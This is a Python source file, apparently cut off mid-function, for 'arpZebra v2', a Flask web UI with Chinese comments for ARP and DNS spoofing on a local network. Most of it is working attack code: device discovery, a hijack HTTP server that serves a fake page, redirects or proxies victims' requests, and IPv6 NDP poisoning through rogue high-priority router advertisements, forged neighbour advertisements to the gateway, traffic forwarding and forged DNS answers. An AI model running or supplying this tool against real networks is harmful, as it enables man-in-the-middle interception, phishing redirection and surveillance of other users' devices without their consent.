#!/usr/bin/env python3
"""
arpZebra v2 - ARP + DNS 欺骗 Web UI

用法（管理员 PowerShell）:
  python arzebra_v2.py
  浏览器: http://127.0.0.1:5002
"""
import json
import os
import re
import socket
import subprocess
import sys
import tempfile
import threading
import time
import traceback

from flask import Flask, jsonify, request, render_template_string
from scapy.all import ARP, Ether, IP, UDP, DNS, DNSRR, srp, sendp, sniff
from scapy.arch.windows import get_windows_if_list

app = Flask(__name__)

S = {
    "npf": None, "desc": "", "mymac": "", "myip": "", "gateway": "",
    "gw_mac": None,
    "devices": {},          # ip -> {mac, first_seen, last_seen, hits, source}
    "target": None, "target_mac": None,
    "watching": False, "watch_thread": None, "_stop_watch": False,
    "running": False, "spoof_thread": None, "sniff_thread": None,
    "arp_tx": 0, "rx": 0, "fwd": 0, "bytes_in": 0, "bytes_out": 0,
    "dns_rules": [], "dns_log": [], "dns_spoofed": 0,
    "start_ts": 0, "flow": [], "err": "", "watch_count": 0,
}
LK = threading.Lock()


def vendor(mac):
    p = mac[:8].upper().replace(":", "-")
    m = {
        "F8-53-29": "Huawei", "00-50-56": "VMware", "00-0C-29": "VMware",
        "9C-C7-D3": "Realtek", "90-65-84": "Apple", "A4-50-46": "Apple",
        "8C-85-90": "Apple", "68-7D-00": "Huawei", "24-4B-FE": "Xiaomi",
        "64-09-80": "Xiaomi", "74-AC-B9": "Oppo", "38-BC-01": "Vivo",
        "D0-8A-F5": "Samsung", "58-44-98": "Samsung", "30-C5-99": "Realtek",
        "B0-6B-11": "Unknown", "72-F2-BC": "Unknown",
    }
    if p in m:
        return m[p]
    if p.startswith(("2E", "DA", "02", "3E", "4A", "6A")):
        return "随机MAC"
    return "?"


def is_admin():
    try:
        import ctypes
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False


def list_ifaces():
    out = []
    try:
        for i in get_windows_if_list():
            g, d = i.get("guid", ""), i.get("description", "")
            mac, ips = i.get("mac", ""), i.get("ips", [])
            if not g or not mac:
                continue
            if any(x in d for x in ["LightWeight", "QoS Packet", "Filter Driver-0000", "WFP", "Wi-Fi Direct"]):
                continue
            v4 = [x for x in ips if ":" not in x and not x.startswith("169.254")]
            if not v4:
                continue
            out.append({"npf": f"\\Device\\NPF_{g}", "desc": d, "mac": mac, "ip": v4[0]})
    except Exception:
        pass
    return out


_GW_CACHE = {"ip": None, "ts": 0}


def get_gateway(alias="WLAN"):
    """只从 WLAN 网卡读取网关，带 60 秒缓存（PowerShell 子进程很慢）"""
    now = time.time()
    if _GW_CACHE["ip"] and (now - _GW_CACHE["ts"]) < 60:
        return _GW_CACHE["ip"]
    try:
        cmd = ('powershell -NoProfile -Command '
               '"(Get-NetIPConfiguration -InterfaceAlias \'%s\').IPv4DefaultGateway.NextHop"' % alias)
        o = subprocess.check_output(cmd, shell=True, timeout=15)
        for enc in ("utf-8", "gbk", "latin-1"):
            try:
                t = o.decode(enc)
                break
            except Exception:
                continue
        else:
            t = ""
        for ln in t.splitlines():
            ln = ln.strip()
            if re.match(r"^\d{1,3}(\.\d{1,3}){3}$", ln):
                _GW_CACHE["ip"] = ln
                _GW_CACHE["ts"] = now
                return ln
    except Exception:
        pass
    return None


def resolve_mac(npf, ip, tries=2, timeout=2):
    """解析 IP 的 MAC：优先查系统 ARP 表（快且可靠），失败再用 scapy"""
    own = (S.get("mymac") or "").lower()

    # ---------- 1. 系统 ARP 表 ----------
    try:
        cmd = ('powershell -NoProfile -Command '
               '"(Get-NetNeighbor -IPAddress %s -ErrorAction SilentlyContinue).'
               'LinkLayerAddress"' % ip)
        o = subprocess.check_output(cmd, shell=True, timeout=8)
        txt = o.decode("gbk", errors="replace").strip()
        m = re.search(r"(?:[0-9A-Fa-f]{2}[-:]){5}[0-9A-Fa-f]{2}", txt)
        if m:
            mac = m.group(0).replace("-", ":").lower()
            if mac not in ("00:00:00:00:00:00", "ff:ff:ff:ff:ff:ff", own):
                return mac
    except Exception:
        pass

    # ---------- 2. scapy 主动探测 ----------
    for _ in range(tries):
        try:
            ans, _u = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                          iface=npf, timeout=timeout, verbose=0)
            for _s, r in ans:
                # 欺骗进行时，本机每 1.5 秒就发一次「某 IP is-at 本机 MAC」的伪造应答，
                # srp 会把它当成探测结果。那不是答案，跳过继续等真机
                if own and (r.hwsrc or "").lower() == own:
                    continue
                return r.hwsrc
        except Exception:
            pass
        time.sleep(0.2)
    return None


def add_device(ip, mac, source):
    if not ip or not mac:
        return False
    macl = mac.lower()
    if macl == "00:00:00:00:00:00":
        return False
    # 过滤无效 IP
    if ip in ("0.0.0.0", "255.255.255.255") or ip.startswith("169.254."):
        return False
    # 过滤本机
    if ip == S["myip"]:
        return False
    # 【关键】过滤我们自己发出的伪造包（源 MAC = 本机，但源 IP 不是本机）
    if S["mymac"] and macl == S["mymac"].lower():
        return False
    # 【关键】过滤网关代答（MAC = 网关，但 IP 不是网关）
    if S["gw_mac"] and macl == S["gw_mac"].lower() and ip != S["gateway"]:
        return False
    # 过滤网关自己做为发送方（除非就是想记录网关）
    if ip == S["gateway"] and S["gw_mac"] and macl == S["gw_mac"].lower():
        with LK:
            now = time.time()
            d = S["devices"].get(ip)
            if d:
                d["last_seen"] = now
                d["hits"] += 1
                return False
            S["devices"][ip] = {"mac": mac, "first": now, "last": now,
                                "hits": 1, "source": source}
            return True
    with LK:
        now = time.time()
        d = S["devices"].get(ip)
        if d:
            d["last_seen"] = now
            d["hits"] += 1
            if d["mac"].lower() != macl:
                d["mac"] = mac
            return False
        S["devices"][ip] = {"mac": mac, "first": now, "last": now,
                            "hits": 1, "source": source}
        return True


# ---------- 监听 ----------

def watch_loop():
    def handle(pkt):
        if S["_stop_watch"]:
            return
        try:
            if ARP not in pkt:
                return
            a = pkt[ARP]
            if a.psrc and a.hwsrc:
                add_device(a.psrc, a.hwsrc, "watch")
            if a.op == 2 and a.pdst and a.hwdst and a.hwdst != "00:00:00:00:00:00":
                add_device(a.pdst, a.hwdst, "watch")
        except Exception:
            pass

    try:
        while not S["_stop_watch"]:
            try:
                # timeout 0.8 秒：让 _stop_watch 能被快速响应（原来是 2 秒，暂停要等很久）
                sniff(iface=S["npf"], filter="arp", prn=handle,
                      store=False, timeout=0.8)
            except Exception as e:
                with LK:
                    S["err"] = f"watch: {str(e)[:60]}"
                time.sleep(1)
    finally:
        with LK:
            S["watching"] = False


def pause_watch():
    """暂停监听线程（释放 Npcap 句柄给 srp 用）"""
    if S["watching"]:
        S["_stop_watch"] = True
        time.sleep(1.0)   # watch_loop 的 sniff timeout=0.8，1 秒足够退出
        return True
    return False


def resume_watch(was):
    """恢复监听"""
    if was:
        S["_stop_watch"] = False
        S["watching"] = True
        threading.Thread(target=watch_loop, daemon=True).start()


# ---------- 自动发现 ----------

_AUTO = {
    "enabled": False,
    "thread": None,
    "interval": 15,      # 每 15 秒一轮
    "per_round": 12,     # 每轮最多探测 12 个 IP
    "last_run": 0,
    "rounds": 0,
    "hits": 0,
}
_DEV_FILE = os.path.join(tempfile.gettempdir(), "arzebra_devices.json")


def save_devices():
    """保存设备列表到磁盘（重启后还在）"""
    try:
        with LK:
            data = {ip: {"mac": d["mac"], "hits": d["hits"],
                         "first": d["first"], "last": d["last"]}
                    for ip, d in S["devices"].items() if not d.get("mine")}
        with open(_DEV_FILE, "w", encoding="utf-8") as f:
            json.dump(data, f)
    except Exception:
        pass


def load_devices():
    """启动时加载历史设备"""
    try:
        with open(_DEV_FILE, encoding="utf-8") as f:
            data = json.load(f)
        with LK:
            for ip, d in data.items():
                if ip == S.get("myip") or ip == S.get("gateway"):
                    continue
                S["devices"][ip] = {
                    "mac": d["mac"], "hits": d.get("hits", 1),
                    "first": d.get("first", time.time()),
                    "last": d.get("last", 0),
                    "source": "history",
                }
    except Exception:
        pass


def auto_probe_loop():
    """自动轮询探测：设备列表里的 IP + 手动添加的候选"""
    while _AUTO["enabled"]:
        if not S["npf"] or S["running"]:
            time.sleep(2)      # 欺骗运行时不干扰
            continue

        # 收集候选 IP：历史设备 + 手动候选中最近活跃的
        with LK:
            cands = [ip for ip in S["devices"].keys()
                     if ip not in (S["myip"], S["gateway"])]
        cands.sort(key=lambda ip: -(S["devices"].get(ip, {}).get("last", 0)))
        batch = cands[:_AUTO["per_round"]]

        if batch:
            was = pause_watch()
            try:
                for ip in batch:
                    if not _AUTO["enabled"] or S["running"]:
                        break
                    mac = resolve_mac(S["npf"], ip, tries=1, timeout=1.5)
                    _AUTO["last_run"] = time.time()
                    if not mac:
                        continue
                    gwmac = (S["gw_mac"] or "").lower()
                    if gwmac and mac.lower() == gwmac:
                        continue      # 网关代答，不算在线
                    with LK:
                        d = S["devices"].get(ip)
                        if d:
                            d["mac"] = mac          # 关键：更新真实 MAC
                            d["last"] = time.time()
                            d["hits"] += 1
                            d["source"] = "auto"
                        else:
                            S["devices"][ip] = {"mac": mac, "hits": 1,
                                                "first": time.time(),
                                                "last": time.time(),
                                                "source": "auto"}
                    _AUTO["hits"] += 1
            finally:
                resume_watch(was)
                save_devices()
            _AUTO["rounds"] += 1

        for _ in range(_AUTO["interval"] * 2):
            if not _AUTO["enabled"]:
                break
            time.sleep(0.5)


def start_auto():
    if _AUTO["enabled"]:
        return False
    if not S["npf"]:
        return False
    _AUTO["enabled"] = True
    t = threading.Thread(target=auto_probe_loop, daemon=True)
    t.start()
    _AUTO["thread"] = t
    return True


def stop_auto():
    _AUTO["enabled"] = False
    return True


# ---------- 劫持 HTTP 服务器（集成版）----------

_HTTPD = {
    "running": False,
    "server": None,
    "thread": None,
    "mode": "fake",       # fake / redirect / proxy
    "redirect": "",
    "port": 80,
    "log": [],            # [{t, m, client, host, path}]
    "error": "",
}


def _httpd_log(method, client, host, path):
    with LK:
        _HTTPD["log"].append({
            "t": time.strftime("%H:%M:%S"),
            "m": method,
            "client": client,
            "host": host,
            "path": path[:60],
        })
        if len(_HTTPD["log"]) > 100:
            _HTTPD["log"] = _HTTPD["log"][-100:]


def _load_index_html():
    for p in (os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "index.html"),
              os.path.join(os.getcwd(), "index.html")):
        try:
            with open(p, "rb") as f:
                return f.read()
        except Exception:
            pass
    return b"<h1>DNS Hijacked</h1>"


def _build_handler():
    from http.server import BaseHTTPRequestHandler
    import urllib.request
    import urllib.error

    class H(BaseHTTPRequestHandler):
        server_version = "HijackSrv/1.0"
        protocol_version = "HTTP/1.1"

        def _fake(self):
            body = _load_index_html()
            try:
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.send_header("Content-Length", str(len(body)))
                self.send_header("Cache-Control", "no-store")
                self.end_headers()
                if self.command != "HEAD":
                    self.wfile.write(body)
            except Exception:
                pass

        def _redirect(self):
            try:
                self.send_response(302)
                self.send_header("Location", _HTTPD["redirect"])
                self.send_header("Content-Length", "0")
                self.send_header("Cache-Control", "no-store")
                self.end_headers()
            except Exception:
                pass

        def _proxy(self):
            host = self.headers.get("Host", "")
            if not host:
                return self._fake()
            url = "http://%s%s" % (host, self.path)
            try:
                req = urllib.request.Request(
                    url,
                    headers={k: v for k, v in self.headers.items()
                             if k.lower() not in ("host", "connection", "accept-encoding")},
                    method=self.command)
                if self.command in ("POST", "PUT"):
                    n = int(self.headers.get("Content-Length") or 0)
                    req.data = self.rfile.read(n) if n else b""
                with urllib.request.urlopen(req, timeout=10) as rsp:
                    data = rsp.read()
                    self.send_response(rsp.status)
                    for k, v in rsp.headers.items():
                        if k.lower() in ("transfer-encoding", "connection", "content-length"):
                            continue
                        self.send_header(k, v)
                    self.send_header("Content-Length", str(len(data)))
                    self.end_headers()
                    if self.command != "HEAD":
                        self.wfile.write(data)
            except Exception:
                self._fake()

        def _dispatch(self):
            try:
                _httpd_log(self.command, self.client_address[0],
                           self.headers.get("Host", "-"), self.path)
            except Exception:
                pass
            m = _HTTPD["mode"]
            if m == "redirect" and _HTTPD["redirect"]:
                self._redirect()
            elif m == "proxy":
                self._proxy()
            else:
                self._fake()

        do_GET = _dispatch
        do_HEAD = _dispatch
        do_POST = _dispatch
        do_PUT = _dispatch

        def do_CONNECT(self):
            try:
                _httpd_log("CONNECT", self.client_address[0],
                           self.path, self.path)
                self.send_response(200)
                self.end_headers()
            except Exception:
                pass

        def log_message(self, *a):
            pass

    return H


def start_hijack_server(mode="fake", redirect_to="", port=80):
    import socket
    from http.server import ThreadingHTTPServer
    if _HTTPD["running"]:
        return False, "已在运行"

    class DualStack(ThreadingHTTPServer):
        """IPv6 双栈监听：IPv6 DNS 劫持把 AAAA 指向本机 GUA 时目标会用 IPv6 连入；
        失败自动回退纯 IPv4"""
        address_family = socket.AF_INET6

        def server_bind(self):
            try:
                self.socket.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 0)
            except Exception:
                pass
            return ThreadingHTTPServer.server_bind(self)

    last_err = ""
    # 端口可能处于 TIME_WAIT，重试 3 次
    for attempt in range(3):
        try:
            h = _build_handler()
            try:
                srv = DualStack(("::", int(port)), h)
            except Exception:
                srv = ThreadingHTTPServer(("0.0.0.0", int(port)), h)
            srv.daemon_threads = True
            _HTTPD["server"] = srv
            _HTTPD["mode"] = mode
            _HTTPD["redirect"] = redirect_to
            _HTTPD["port"] = int(port)
            _HTTPD["running"] = True
            _HTTPD["error"] = ""
            t = threading.Thread(target=srv.serve_forever, daemon=True)
            t.start()
            _HTTPD["thread"] = t
            return True, ""
        except OSError as e:
            last_err = str(e)[:100]
            if "10048" in last_err or "Address already in use" in last_err or "仅允许" in last_err:
                time.sleep(1.5)
                continue
            break
        except Exception as e:
            last_err = str(e)[:100]
            break

    _HTTPD["error"] = last_err
    return False, last_err


def stop_hijack_server():
    try:
        if _HTTPD["server"]:
            _HTTPD["server"].shutdown()
            _HTTPD["server"].server_close()
    except Exception:
        pass
    _HTTPD["server"] = None
    _HTTPD["running"] = False
    return True


@app.route("/api/dns/test")
def api_dns_test():
    """测试某个域名会不会被劫持（实时，用当前运行配置）"""
    try:
        q = (request.args.get("q") or "").strip()
        if not q:
            return err("缺少 q 参数")
        addr = dns_match(q)
        is_target = _is_redirect_target(q)
        return jsonify({
            "ok": True,
            "q": q,
            "hijacked": addr is not None,
            "address": addr,
            "is_redirect_target": is_target,
            "rules": [p for _r, _a, p in S["dns_rules"]],
            "redirect": _HTTPD.get("redirect", ""),
        })
    except Exception as e:
        return err("dns test: " + str(e), 500)


@app.route("/api/server/start", methods=["POST"])
def api_server_start():
    try:
        d = request.get_json(force=True) or {}
        mode = d.get("mode", "fake")
        redirect_to = d.get("redirect", "")
        port = int(d.get("port", 80))
        if mode == "redirect" and not redirect_to:
            return err("跳转模式需要填写目标地址")

        # 自动检查：跳转目标是否会被 DNS 规则劫持
        warn = ""
        if mode == "redirect":
            th = _extract_host(redirect_to)
            if th:
                for rx, addr, pat in S["dns_rules"]:
                    try:
                        if rx.search(th):
                            warn = "目标 %s 会被规则 '%s' 劫持，已自动放行" % (th, pat)
                            break
                    except Exception:
                        pass

        stop_hijack_server()
        time.sleep(0.5)
        okk, e = start_hijack_server(mode, redirect_to, port)
        if not okk:
            return err("启动失败: " + e, 500)
        return ok(mode=mode, port=port, redirect=redirect_to, warn=warn)
    except Exception as e:
        return err("server start: " + str(e), 500)


@app.route("/api/server/stop", methods=["POST"])
def api_server_stop():
    try:
        stop_hijack_server()
        return ok()
    except Exception as e:
        return err("server stop: " + str(e), 500)


@app.route("/api/server/status")
def api_server_status():
    with LK:
        return jsonify({
            "ok": True,
            "running": _HTTPD["running"],
            "mode": _HTTPD["mode"],
            "redirect": _HTTPD["redirect"],
            "port": _HTTPD["port"],
            "error": _HTTPD["error"],
            "log": _HTTPD["log"][-20:][::-1],
        })


# ---------- IPv6 NDP 模块 ----------

_V6 = {
    "running": False,
    "stop": False,
    "thread": None,
    "my_ll": None,
    "gw_ll": None,
    "gw_mac": None,
    "ra": 0,
    "up": 0,
    "down": 0,
    "fwd_up": 0,
    "fwd_down": 0,
    "learned": set(),
    "err": "",
    "start_ts": 0,
}


def _v6_key(a):
    """IPv6 地址统一成 16 字节再比较（系统邻居表和 scapy 的文本写法可能不一样）"""
    try:
        return socket.inet_pton(socket.AF_INET6, (a or "").split("%")[0])
    except Exception:
        return None


def _v6_known(addr):
    """这个 IPv6 地址是不是手机的：学到的上行源地址之一，或目标的链路本地地址"""
    k = _v6_key(addr)
    if not k:
        return False
    with LK:
        known = list(_V6["learned"])[:200]
        tgt_ll = _V6.get("target_ll")
    return _v6_key(tgt_ll) == k or any(_v6_key(a) == k for a in known)


def _v6_ps(cmd, timeout=12):
    """执行 PowerShell（列表参数形式，不经 shell 拼接）"""
    try:
        o = subprocess.check_output(["powershell", "-NoProfile", "-Command", cmd],
                                    timeout=timeout,
                                    stderr=subprocess.DEVNULL)
        for enc in ("utf-8", "gbk", "latin-1"):
            try:
                return o.decode(enc).strip()
            except Exception:
                continue
    except Exception:
        pass
    return ""


def _v6_get_ll():
    """获取本机链路本地 IPv6"""
    out = _v6_ps("(Get-NetIPAddress -AddressFamily IPv6 -InterfaceAlias 'WLAN' "
                 "-ErrorAction SilentlyContinue | Where-Object { $_.IPAddress -like 'fe80*' } | "
                 "Select-Object -First 1).IPAddress")
    for line in out.splitlines():
        line = line.strip()
        if line.lower().startswith("fe80"):
            return line.split("%")[0]
    return None


def _v6_get_gw():
    """获取 IPv6 网关 LL 和 MAC（三层 fallback）"""
    gw_ll = None
    gw_mac = None

    # 1. 网关 LL
    out = _v6_ps("(Get-NetRoute -DestinationPrefix '::/0' -ErrorAction SilentlyContinue | "
                 "Sort-Object RouteMetric | Select-Object -First 1).NextHop")
    for line in out.splitlines():
        line = line.strip()
        if ":" in line and line.lower().startswith("fe80"):
            gw_ll = line.split("%")[0]
            break
        if ":" in line:
            gw_ll = line.split("%")[0]
            break

    # 2. 网关 MAC：先查 NDP 表
    if gw_ll:
        out = _v6_ps("(Get-NetNeighbor -AddressFamily IPv6 -IPAddress '%s' "
                     "-ErrorAction SilentlyContinue).LinkLayerAddress" % gw_ll)
        m = re.search(r"(?:[0-9A-Fa-f]{2}[-:]){5}[0-9A-Fa-f]{2}", out)
        if m:
            mac = m.group(0).replace("-", ":").lower()
            if mac not in ("00:00:00:00:00:00", "ff:ff:ff:ff:ff:ff"):
                gw_mac = mac

    # 3. fallback：从 IPv4 ARP 表查网关 MAC（网关 IPv4 = S["gateway"]）
    if not gw_mac and S.get("gateway"):
        out = _v6_ps("(Get-NetNeighbor -AddressFamily IPv4 -IPAddress '%s' "
                     "-ErrorAction SilentlyContinue).LinkLayerAddress" % S["gateway"])
        m = re.search(r"(?:[0-9A-Fa-f]{2}[-:]){5}[0-9A-Fa-f]{2}", out)
        if m:
            mac = m.group(0).replace("-", ":").lower()
            if mac not in ("00:00:00:00:00:00", "ff:ff:ff:ff:ff:ff"):
                gw_mac = mac

    # 4. 再 fallback：扫 NDP 表找 fe80 邻居
    if not gw_mac:
        out = _v6_ps("Get-NetNeighbor -AddressFamily IPv6 -ErrorAction SilentlyContinue | "
                     "Where-Object { $_.IPAddress -like 'fe80*' -and "
                     "$_.LinkLayerAddress -ne '00-00-00-00-00-00' } | "
                     "ForEach-Object { $_.LinkLayerAddress }")
        m = re.search(r"(?:[0-9A-Fa-f]{2}[-:]){5}[0-9A-Fa-f]{2}", out)
        if m:
            mac = m.group(0).replace("-", ":").lower()
            if mac not in ("00:00:00:00:00:00", "ff:ff:ff:ff:ff:ff") \
                    and mac != (S.get("mymac") or "").lower():
                gw_mac = mac

    return gw_ll, gw_mac


def _v6_ra_loop():
    from scapy.all import (Ether, IPv6, ICMPv6ND_RA,
                           ICMPv6NDOptSrcLLAddr, sendp)
    while not _V6["stop"]:
        try:
            # 已知目标 MAC/LL 时单播 RA（只影响目标，不干扰同 AP 其他设备）
            tgt_ll = _V6.get("target_ll")
            tgt_mac = _V6.get("target_mac")
            if tgt_ll and tgt_mac:
                eth_dst, ip_dst = tgt_mac, tgt_ll
            else:
                eth_dst, ip_dst = "33:33:00:00:00:01", "ff02::1"
            # prf=1 (High)：目标把本机设为优先级最高的默认路由（真网关一般是 Medium）
            pkt = (Ether(src=S["mymac"], dst=eth_dst) /
                   IPv6(src=_V6["my_ll"], dst=ip_dst, hlim=255) /
                   ICMPv6ND_RA(chlim=64, routerlifetime=1800, prf=1) /
                   ICMPv6NDOptSrcLLAddr(lladdr=S["mymac"]))
            sendp(pkt, iface=S["npf"], verbose=0)
            with LK:
                _V6["ra"] += 1
        except Exception as e:
            with LK:
                _V6["err"] = "RA: %s" % str(e)[:50]
        time.sleep(2.0)


def _v6_na_gw_loop():
    """向网关发主动 NA：把目标学到的全局 IPv6 地址指向本机 MAC
    （等价于 IPv4 里对网关的 ARP 投毒，让回程流量经过我们）
    """
    from scapy.all import (Ether, IPv6, ICMPv6ND_NA,
                           ICMPv6NDOptDstLLAddr, sendp)
    while not _V6["stop"]:
        try:
            if _V6.get("gw_mac") and _V6.get("gw_ll"):
                with LK:
                    addrs = [a for a in _V6["learned"]
                             if not a.lower().startswith(("fe80", "ff"))][:20]
                for addr in addrs:
                    na = (Ether(src=S["mymac"], dst=_V6["gw_mac"]) /
                          IPv6(src=addr, dst=_V6["gw_ll"], hlim=255) /
                          ICMPv6ND_NA(tgt=addr, R=0, S=0, O=1) /
                          ICMPv6NDOptDstLLAddr(lladdr=S["mymac"]))
                    sendp(na, iface=S["npf"], verbose=0)
                    with LK:
                        _V6["na_gw"] = _V6.get("na_gw", 0) + 1
        except Exception as e:
            with LK:
                _V6["err"] = "NA_gw: %s" % str(e)[:50]
        time.sleep(5.0)


def _v6_lookup_target_addrs(tmac):
    """从系统 NDP 表查目标 MAC 对应的 IPv6 地址：返回 (链路本地, [全局地址])"""
    tm = (tmac or "").lower()
    if not tm:
        return None, []
    out = _v6_ps("Get-NetNeighbor -AddressFamily IPv6 -ErrorAction SilentlyContinue | "
                 "Where-Object { $_.LinkLayerAddress } | "
                 "ForEach-Object { \"$($_.IPAddress)|$($_.LinkLayerAddress)\" }")
    ll, guas = None, []
    for line in out.splitlines():
        if "|" not in line:
            continue
        a, m = line.split("|", 1)
        if m.strip().replace("-", ":").lower() != tm:
            continue
        a = a.strip().split("%")[0]
        if not a or a.lower().startswith("ff"):
            continue
        if a.lower().startswith("fe80"):
            ll = ll or a
        else:
            guas.append(a)
    return ll, guas


def _v6_get_my_gua():
    """本机全局 IPv6（AAAA 应答用；没有则对 AAAA 回 NODATA 让目标回落 IPv4）"""
    out = _v6_ps("Get-NetIPAddress -AddressFamily IPv6 -ErrorAction SilentlyContinue | "
                 "Where-Object { $_.IPAddress -match '^(2|3)' } | "
                 "Select-Object -First 1 -ExpandProperty IPAddress")
    for line in out.splitlines():
        line = line.strip()
        if ":" in line and not line.lower().startswith(("fe80", "ff")):
            return line.split("%")[0]
    return None


_v6_arp_cache = {"t": 0, "mac": None}


def _v6_dst_mac():
    """查目标设备 MAC（IPv6 下行转发用）
    已指定目标时直接用其 MAC；否则查系统 ARP 表兜底
    """
    now = time.time()

    def _ok(mac):
        return mac and mac not in ("ff:ff:ff:ff:ff:ff", "00:00:00:00:00:00") \
            and mac != (S.get("mymac") or "").lower() \
            and mac != (S.get("gw_mac") or "").lower() \
            and mac != (_V6.get("gw_mac") or "").lower()

    # 0. v6 启动时指定的目标 → 直接用（但要是本机/网关的 MAC 就不能用）
    tm = (_V6.get("target_mac") or "").lower()
    if _ok(tm):
        _v6_arp_cache["mac"] = tm
        _v6_arp_cache["t"] = now
        return tm

    # 10 秒缓存：下面两步都要起 PowerShell，不能每个下行包都查一遍
    cached = (_v6_arp_cache["mac"] or "").lower()
    if _ok(cached) and now - _v6_arp_cache["t"] < 10:
        return cached

    # 1. 精确查目标 IPv4
    tgt = S.get("target")
    if tgt:
        out = _v6_ps("(Get-NetNeighbor -AddressFamily IPv4 -IPAddress '%s' "
                     "-ErrorAction SilentlyContinue).LinkLayerAddress" % tgt)
        m = re.search(r"(?:[0-9A-Fa-f]{2}[-:]){5}[0-9A-Fa-f]{2}", out)
        if m:
            mac = m.group(0).replace("-", ":").lower()
            if _ok(mac):
                _v6_arp_cache["mac"] = mac
                _v6_arp_cache["t"] = now
                return mac

    # 2. 退化：扫所有 172.20.* 但排除本机和网关
    out = _v6_ps("Get-NetNeighbor -AddressFamily IPv4 -ErrorAction SilentlyContinue | "
                 "Where-Object { $_.LinkLayerAddress -ne '00-00-00-00-00-00' -and "
                 "$_.IPAddress -like '172.20.*' -and $_.State -ne 'Unreachable' } | "
                 "ForEach-Object { $_.LinkLayerAddress }")
    for line in out.splitlines():
        m = re.search(r"(?:[0-9A-Fa-f]{2}[-:]){5}[0-9A-Fa-f]{2}", line)
        if m:
            mac = m.group(0).replace("-", ":").lower()
            if _ok(mac):
                _v6_arp_cache["mac"] = mac
                _v6_arp_cache["t"] = now
                return mac
    return None


def _v6_sniff_loop():
    from scapy.all import (Ether, IPv6, UDP, DNS, sniff, sendp,
                           ICMPv6ND_NS, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr)
    my_mac = (S["mymac"] or "").lower()
    gw_ll = _V6["gw_ll"]
    gw_mac = (_V6["gw_mac"] or "").lower()
    tgt_mac = (_V6.get("target_mac") or "").lower()

    def handle(pkt):
        if _V6["stop"]:
            return
        try:
            # 诊断：统计所有看到的 IPv6 包（含不发给我们的）
            if IPv6 in pkt and Ether in pkt:
                with LK:
                    _V6["seen"] = _V6.get("seen", 0) + 1
                    edst = (pkt[Ether].dst or "").lower()
                    if edst != my_mac and not edst.startswith("33:33"):
                        _V6["seen_notme"] = _V6.get("seen_notme", 0) + 1
                        if len(_V6.get("other_src", [])) < 20:
                            _V6.setdefault("other_src", []).append(pkt[Ether].src)

            # NS 抢答
            if ICMPv6ND_NS in pkt:
                ns = pkt[ICMPv6ND_NS]
                tgt = ns.tgt
                esrc = (pkt[Ether].src or "").lower() if Ether in pkt else ""
                if not tgt or tgt == _V6["my_ll"]:
                    return
                is_gw = (gw_ll and tgt == gw_ll)
                is_known = _v6_known(tgt)
                is_gw_ask = (gw_mac and esrc == gw_mac and is_known)
                if not (is_gw or is_gw_ask):
                    return
                na = (Ether(src=S["mymac"], dst=pkt[Ether].src) /
                      IPv6(src=tgt, dst=pkt[IPv6].src, hlim=255) /
                      ICMPv6ND_NA(tgt=tgt, R=0, S=1, O=1) /
                      ICMPv6NDOptDstLLAddr(lladdr=S["mymac"]))
                sendp(na, iface=S["npf"], verbose=0)
                return

            if IPv6 not in pkt or Ether not in pkt:
                return
            if (pkt[Ether].dst or "").lower() != my_mac:
                return

            src, dst = pkt[IPv6].src, pkt[IPv6].dst
            esrc = (pkt[Ether].src or "").lower()

            if gw_mac:
                is_down = (esrc == gw_mac)
                is_up = (not is_down) and (esrc != my_mac)
            else:
                is_up = not (dst.startswith("fe80") or dst.startswith("ff"))
                is_down = not (src.startswith("fe80") or src.startswith("ff"))

            # 只学习目标设备的上行源地址（未指定目标时才泛学）
            if is_up and not src.lower().startswith(("fe80", "ff")) \
                    and (not tgt_mac or esrc == tgt_mac):
                with LK:
                    _V6["learned"].add(src)

            # 网关发给本机 MAC 的包里，只有「目的地址是手机的」才是要转发的下行。
            # 目的地址是本机自己的，是电脑自己的上网流量，不能往外转
            if is_down and not _v6_known(dst):
                return

            with LK:
                if is_up:
                    _V6["up"] += 1
                elif is_down:
                    _V6["down"] += 1

            # ---------- DNS 捕获 / 伪造（IPv6 侧，规则与 IPv4 共用） ----------
            if UDP in pkt and DNS in pkt and pkt[DNS].qr == 0 and pkt[DNS].qd:
                qd = pkt[DNS].qd
                try:
                    qn = qd.qname.decode(errors="replace").rstrip(".")
                except Exception:
                    qn = ""
                qn = sanitize_qname(qn)
                if qn:
                    with LK:
                        S["dns_log"].append({"t": time.strftime("%H:%M:%S"), "q": qn})
                        if len(S["dns_log"]) > 600:
                            S["dns_log"] = S["dns_log"][-600:]
                    if int(qd.qtype) in (1, 28):      # A / AAAA
                        fake = dns_match(qn)
                        if fake:
                            _v6_dns_reply(pkt, fake)
                            return          # 已伪造，不转发原始查询

            if is_up and gw_mac:
                sendp(Ether(src=S["mymac"], dst=gw_mac) / pkt[IPv6],
                      iface=S["npf"], verbose=0)
                with LK:
                    _V6["fwd_up"] += 1
            elif is_down:
                dm = _v6_dst_mac()
                if dm:
                    sendp(Ether(src=S["mymac"], dst=dm) / pkt[IPv6],
                          iface=S["npf"], verbose=0)
                    with LK:
                        _V6["fwd_down"] += 1
        except Exception:
            pass

    # 看门狗：定期重启 sniff（原 7200 秒超时后会静默死亡、running 状态失真）
    try:
        while not _V6["stop"]:
            try:
                sniff(iface=S["npf"], prn=handle, store=False,
                      filter="ip6", timeout=120)
            except Exception as e:
                with LK:
                    _V6["err"] = "v6sniff: %s" % str(e)[:50]
                time.sleep(1)
    finally:
        with LK:
            _V6["running"] = False


def _v6_start(target=None):
    """启动 IPv6 NDP 欺骗。可选指定目标 IPv4（用其 MAC 做单播 RA + 精确下行 + NA 投毒范围）"""
    if _V6["running"]:
        return False, "IPv6 已在运行"
    if not S["npf"]:
        return False, "未选网卡"

    my_ll = _v6_get_ll()
    if not my_ll:
        return False, "本机无链路本地 IPv6 地址"
    gw_ll, gw_mac = _v6_get_gw()

    # 停监听释放 Npcap 句柄（v6 sniff 要接管，与 /api/start 相同）
    if S["watching"]:
        S["_stop_watch"] = True
        S["watching"] = False
        time.sleep(1.2)

    # 可选目标：解析 MAC（单播 RA / 精确下行转发 / 网关 NA 投毒范围）
    tgt_ip, tgt_mac, tgt_ll, tgt_guas = None, None, None, []
    t = (target or "").strip()
    if t:
        if not valid_ipv4(t):
            return False, "目标 IP 格式不对"
